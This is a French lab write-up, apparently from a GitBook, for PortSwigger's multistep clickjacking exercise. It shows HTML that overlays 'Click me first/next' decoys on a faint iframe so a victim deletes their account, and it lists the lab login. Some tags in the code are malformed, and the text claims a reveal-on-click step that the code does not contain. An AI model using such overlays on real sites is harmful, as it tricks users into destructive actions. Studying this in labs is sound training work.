---
icon: arrow-pointer
---

# Clickjacking en plusieurs étapes

### Multistep clickjacking

{% embed url="https://portswigger.net/web-security/clickjacking/lab-multistep" %}

**Objectif :** tromper l'utilisateur pour qu'il clique sur le bouton _Delete account_ puis confirme la boîte de dialogue de confirmation en cliquant successivement sur deux leurres : **"Click me first"** puis **"Click me next"**.

**Identifiants fournis pour se connecter au compte (lab) :** `wiener:peter`

* La page contient un bouton **supprimer le compte** suivi d'une boîte de confirmation ("Êtes-vous sûr ?") — il faut donc déclencher deux actions successives.

<figure><img src="../../.gitbook/assets/image (354).png" alt=""><figcaption></figcaption></figure>

* L'idée est superposer deux zones cliquables (div leurres) au-dessus d'un `iframe` pointant sur la page `/my-account` : la première cible le bouton **Delete account**, la seconde cible le bouton de confirmation qui apparaît ensuite.

<figure><img src="../../.gitbook/assets/image (355).png" alt="" width="563"><figcaption></figcaption></figure>

* On rend l'iframe semi-transparent (ou faible opacité) pour que l'utilisateur voie le leurre mais clique réellement sur les éléments de la page ciblée.

```html
<style>
iframe{
height: 700px;
opacity: 0.1;
}
.first{
position: absolute;
top: 500px;
left: 100px;
}
.next{
position: absolute;
top: 500px;
left: 200px;
}

</style>

<div class="first" Click me first</div>
<div class="next" Click me next</div>
<iframe src="https://0a23007b030f8bc780c8179e00450062.web-security-academy.net/my-account"</iframe>
```

<figure><img src="../../.gitbook/assets/image (357).png" alt="" width="429"><figcaption></figcaption></figure>

Le code ci-dessous positionne l'iframe, place deux leurres et fait apparaître le second leurre seulement après clic sur le premier. Le `iframe` pointe vers l'URL du lab `/my-account`

```html
<style>
iframe{
height: 700px;
opacity: 0.1;
}
.first{
position: absolute;
top: 500px;
left: 100px;
}
.next{
position: absolute;
top: 310px;
left: 110px;
}

</style>

<div class="first"> Click me first</div>
<div class="next">Click me next</div>
<iframe src="https://0a23007b030f8bc780c8179e00450062.web-security-academy.net/my-account"</iframe>
```

<figure><img src="../../.gitbook/assets/image (358).png" alt="" width="337"><figcaption></figcaption></figure>
